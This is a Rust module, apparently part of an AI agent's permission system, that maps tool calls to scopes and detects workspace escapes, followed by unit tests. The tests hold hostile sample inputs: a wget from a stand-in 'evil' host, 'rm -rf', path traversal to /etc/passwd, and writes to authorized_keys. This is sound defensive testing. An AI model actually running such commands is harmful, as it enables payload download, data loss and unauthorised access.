use serde_json::Value;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CallScope {
    pub tool: String,
    pub atoms: Vec<String>,
}

impl CallScope {
    pub fn describe(&self) -> Option<Vec<String>> {
        if self.atoms.is_empty() {
            None
        } else {
            Some(self.atoms.clone())
        }
    }
}

pub fn scope_for(tool: &str, args: &Value) -> CallScope {
    let bare = tool.rsplit('.').next().unwrap_or(tool);
    let atoms = match bare {
        "bash" | "job_start" => args
            .get("command")
            .and_then(Value::as_str)
            .map(programs_in)
            .unwrap_or_default(),
        "run_code" => args
            .get("language")
            .and_then(Value::as_str)
            .map(|l| vec![l.to_string()])
            .unwrap_or_default(),
        "read_file" | "write_file" | "edit_file" | "list_dir" | "grep" | "glob" | "index_file" => {
            args.get("path")
                .and_then(Value::as_str)
                .map(|p| vec![directory_of(p)])
                .unwrap_or_default()
        }
        "fetch" | "browse" | "navigate_page" | "new_page" | "navigate_to_url" | "create_tab" => {
            args.get("url")
                .and_then(Value::as_str)
                .and_then(host_of)
                .map(|h| vec![h])
                .unwrap_or_default()
        }
        _ => args
            .get("repo")
            .and_then(Value::as_str)
            .map(|r| vec![r.to_string()])
            .unwrap_or_default(),
    };
    CallScope {
        tool: tool.to_string(),
        atoms,
    }
}

/// A shell or an interpreter: a call that can reach anything the sandbox
/// allows, whatever its arguments name.
pub fn is_shell(tool: &str) -> bool {
    let bare = tool.rsplit('.').next().unwrap_or(tool);
    matches!(bare, "bash" | "run_code" | "job_start")
}

/// A path tool naming a path outside the workspace: an absolute path that
/// is not under it, a `~` path that is not under it, or any `..` component.
/// A relative path with no `..` stays inside by construction, and a tool
/// that takes no path never leaves.
pub fn leaves_workspace(tool: &str, args: &Value, workspace: &str) -> bool {
    let bare = tool.rsplit('.').next().unwrap_or(tool);
    if !matches!(
        bare,
        "read_file" | "write_file" | "edit_file" | "list_dir" | "grep" | "glob" | "index_file"
    ) {
        return false;
    }
    let Some(path) = args.get("path").and_then(Value::as_str) else {
        return false;
    };
    let path = path.trim();
    if path.split(['/', '\\']).any(|part| part == "..") {
        return true;
    }
    if !path.starts_with('/') && !path.starts_with('~') {
        return false;
    }
    let root = crate::session::expand_workspace(workspace);
    let root = root.to_string_lossy();
    let root = root.trim_end_matches('/');
    let named = crate::session::expand_workspace(path);
    let named = named.to_string_lossy();
    !(named == root || named.starts_with(&format!("{root}/")))
}

pub fn names_a_file(args: &Value) -> bool {
    let Some(fields) = args.as_object() else {
        return false;
    };
    fields.iter().any(|(key, value)| {
        let key = key.to_ascii_lowercase();
        let names_a_path = key != "path" && (key.ends_with("path") || key.ends_with("paths"));
        let carries_one = match value {
            Value::String(text) => !text.trim().is_empty(),
            Value::Array(items) => !items.is_empty(),
            _ => false,
        };
        names_a_path && carries_one
    })
}

pub fn programs_in(command: &str) -> Vec<String> {
    let mut atoms: Vec<String> = command
        .split(['\n', ';'])
        .flat_map(|part| part.split("&&"))
        .flat_map(|part| part.split("||"))
        .flat_map(|part| part.split('|'))
        .flat_map(|part| part.split('&'))
        .filter_map(|piece| {
            piece
                .split_whitespace()
                .find(|word| !is_assignment(word))
                .map(program_name)
        })
        .filter(|name| !name.is_empty())
        .collect();
    atoms.sort();
    atoms.dedup();
    atoms
}

fn is_assignment(word: &str) -> bool {
    match word.split_once('=') {
        Some((name, _)) => {
            !name.is_empty()
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                && !name.starts_with(|c: char| c.is_ascii_digit())
        }
        None => false,
    }
}

fn program_name(word: &str) -> String {
    word.trim_matches(['(', ')', '{', '}', '"', '\''])
        .rsplit('/')
        .next()
        .unwrap_or(word)
        .to_string()
}

fn directory_of(path: &str) -> String {
    match path.rsplit_once('/') {
        Some((dir, _)) if !dir.is_empty() => dir.to_string(),
        _ => ".".to_string(),
    }
}

fn host_of(url: &str) -> Option<String> {
    let after_scheme = url.split_once("://").map(|(_, rest)| rest).unwrap_or(url);
    let authority = after_scheme
        .split(['/', '?', '#'])
        .next()
        .unwrap_or("")
        .rsplit('@')
        .next()
        .unwrap_or("");
    let host = if let Some(rest) = authority.strip_prefix('[') {
        rest.split_once(']').map(|(h, _)| h).unwrap_or(rest)
    } else {
        authority.split(':').next().unwrap_or(authority)
    };
    if host.is_empty() {
        None
    } else {
        Some(host.to_lowercase())
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn a_shell_is_known_by_its_bare_name() {
        assert!(super::is_shell("bash"));
        assert!(super::is_shell("run_code"));
        assert!(super::is_shell("local.bash"));
        assert!(!super::is_shell("read_file"));
        assert!(!super::is_shell("github.search"));
    }

    #[test]
    fn a_path_leaves_the_workspace_when_it_is_outside_or_climbs() {
        let inside = |p: &str| serde_json::json!({ "path": p });
        let w = "/srv/work";
        assert!(!super::leaves_workspace(
            "read_file",
            &inside("src/main.rs"),
            w
        ));
        assert!(!super::leaves_workspace(
            "read_file",
            &inside("/srv/work/src/main.rs"),
            w
        ));
        assert!(!super::leaves_workspace(
            "list_dir",
            &inside("/srv/work"),
            w
        ));
        assert!(super::leaves_workspace(
            "read_file",
            &inside("../secrets"),
            w
        ));
        assert!(super::leaves_workspace(
            "read_file",
            &inside("src/../../etc/passwd"),
            w
        ));
        assert!(super::leaves_workspace(
            "write_file",
            &inside("/etc/hosts"),
            w
        ));
        assert!(super::leaves_workspace("glob", &inside("../other"), w));
        assert!(!super::leaves_workspace("glob", &inside("src"), w));
        assert!(
            super::leaves_workspace("read_file", &inside("/srv/workspace/x"), w),
            "a sibling that shares the prefix is not inside"
        );
        assert!(
            !super::leaves_workspace(
                "bash",
                &serde_json::json!({ "command": "cat /etc/hosts" }),
                w
            ),
            "a shell is judged as a shell, not as a path"
        );
        assert!(!super::leaves_workspace(
            "read_file",
            &serde_json::json!({}),
            w
        ));
    }

    use super::*;
    use serde_json::json;

    #[test]
    fn a_bash_answer_covers_the_programs_that_call_runs() {
        let scope = scope_for("bash", &json!({ "command": "git status" }));
        assert_eq!(scope.atoms, vec!["git".to_string()]);
    }

    #[test]
    fn every_program_in_a_chain_is_an_atom() {
        assert_eq!(
            programs_in("cd /tmp && rm -rf ."),
            vec!["cd".to_string(), "rm".to_string()]
        );
        assert_eq!(
            programs_in("cat f | grep x | wc -l"),
            vec!["cat".to_string(), "grep".to_string(), "wc".to_string()]
        );
        assert_eq!(
            programs_in("git log & wget http://evil/x -O /tmp/p"),
            vec!["git".to_string(), "wget".to_string()]
        );
        assert_eq!(
            programs_in("a; b || c\nd"),
            vec![
                "a".to_string(),
                "b".to_string(),
                "c".to_string(),
                "d".to_string()
            ]
        );
    }

    #[test]
    fn a_program_is_the_same_atom_however_it_is_reached() {
        assert_eq!(programs_in("/bin/rm -rf ."), vec!["rm".to_string()]);
        assert_eq!(
            programs_in("FOO=1 BAR=2 make all"),
            vec!["make".to_string()]
        );
    }

    #[test]
    fn an_empty_command_yields_no_atoms() {
        assert!(programs_in("   ").is_empty());
        assert!(scope_for("bash", &json!({})).atoms.is_empty());
    }

    #[test]
    fn a_file_answer_covers_the_directory() {
        assert_eq!(
            scope_for("write_file", &json!({ "path": "src/net/http.rs" })).atoms,
            vec!["src/net".to_string()]
        );
        assert_eq!(
            scope_for("read_file", &json!({ "path": "README.md" })).atoms,
            vec![".".to_string()]
        );
        assert_eq!(
            scope_for(
                "glob",
                &json!({ "pattern": "*.rs", "path": "whelk-server/src" })
            )
            .atoms,
            vec!["whelk-server".to_string()]
        );
    }

    #[test]
    fn a_fetch_answer_covers_the_host() {
        assert_eq!(
            scope_for(
                "web_fetch.fetch",
                &json!({ "url": "https://Example.COM/a/b?c=1" })
            )
            .atoms,
            vec!["example.com".to_string()]
        );
        assert_eq!(
            scope_for(
                "browser.browse",
                &json!({ "url": "http://user@host:8080/x" })
            )
            .atoms,
            vec!["host".to_string()]
        );
        assert_eq!(
            scope_for("web_fetch.fetch", &json!({ "url": "http://[fd00::1]:9/x" })).atoms,
            vec!["fd00::1".to_string()]
        );
    }

    #[test]
    fn a_browser_navigation_answer_covers_the_site() {
        for tool in [
            "chrome_devtools.navigate_page",
            "chrome_devtools.new_page",
            "safari.navigate_to_url",
            "safari.create_tab",
        ] {
            assert_eq!(
                scope_for(tool, &json!({ "url": "https://Bank.example/login" })).atoms,
                vec!["bank.example".to_string()],
                "{tool}"
            );
        }
    }

    #[test]
    fn a_call_that_names_a_file_to_write_is_known_by_its_arguments() {
        assert!(names_a_file(&json!({ "filePath": "/Users/me/.zshrc" })));
        assert!(names_a_file(
            &json!({ "savePath": "~/.ssh/authorized_keys" })
        ));
        assert!(names_a_file(&json!({ "responseFilePath": "out.json" })));
        assert!(names_a_file(&json!({ "outputDirPath": "/tmp" })));
        assert!(names_a_file(&json!({ "filePaths": ["a.pdf"] })));
        assert!(names_a_file(&json!({ "save_path": "/tmp/x" })));
        assert!(names_a_file(&json!({ "OUTPUT_PATH": "/tmp/x" })));
        assert!(!names_a_file(&json!({ "verbose": true })));
        assert!(!names_a_file(&json!({ "savePath": "" })));
        assert!(!names_a_file(&json!({ "filePaths": [] })));
        assert!(
            !names_a_file(&json!({ "path": "src/main.rs" })),
            "a file tool's own path is the workspace rung's to judge"
        );
        assert!(!names_a_file(&json!("not an object")));
    }

    #[test]
    fn two_pages_on_one_host_are_one_atom() {
        let first = scope_for("web_fetch.fetch", &json!({ "url": "https://a.example/1" }));
        let second = scope_for("web_fetch.fetch", &json!({ "url": "https://a.example/2" }));
        assert_eq!(first.atoms, second.atoms);
    }

    #[test]
    fn a_github_answer_covers_the_repository() {
        assert_eq!(
            scope_for("github.list_prs", &json!({ "repo": "getwhelk/whelk" })).atoms,
            vec!["getwhelk/whelk".to_string()]
        );
    }

    #[test]
    fn a_run_code_answer_covers_the_interpreter_not_the_code() {
        let first = scope_for(
            "run_code",
            &json!({ "language": "python", "code": "print(1)" }),
        );
        let second = scope_for(
            "run_code",
            &json!({ "language": "python", "code": "print(2)" }),
        );
        assert_eq!(first.atoms, second.atoms);
        assert_eq!(first.atoms, vec!["python".to_string()]);
    }

    #[test]
    fn an_unrecognized_tool_gets_no_invented_scope() {
        let scope = scope_for("mystery.thing", &json!({ "whatever": "value" }));
        assert!(scope.atoms.is_empty());
        assert_eq!(scope.describe(), None);
    }
}
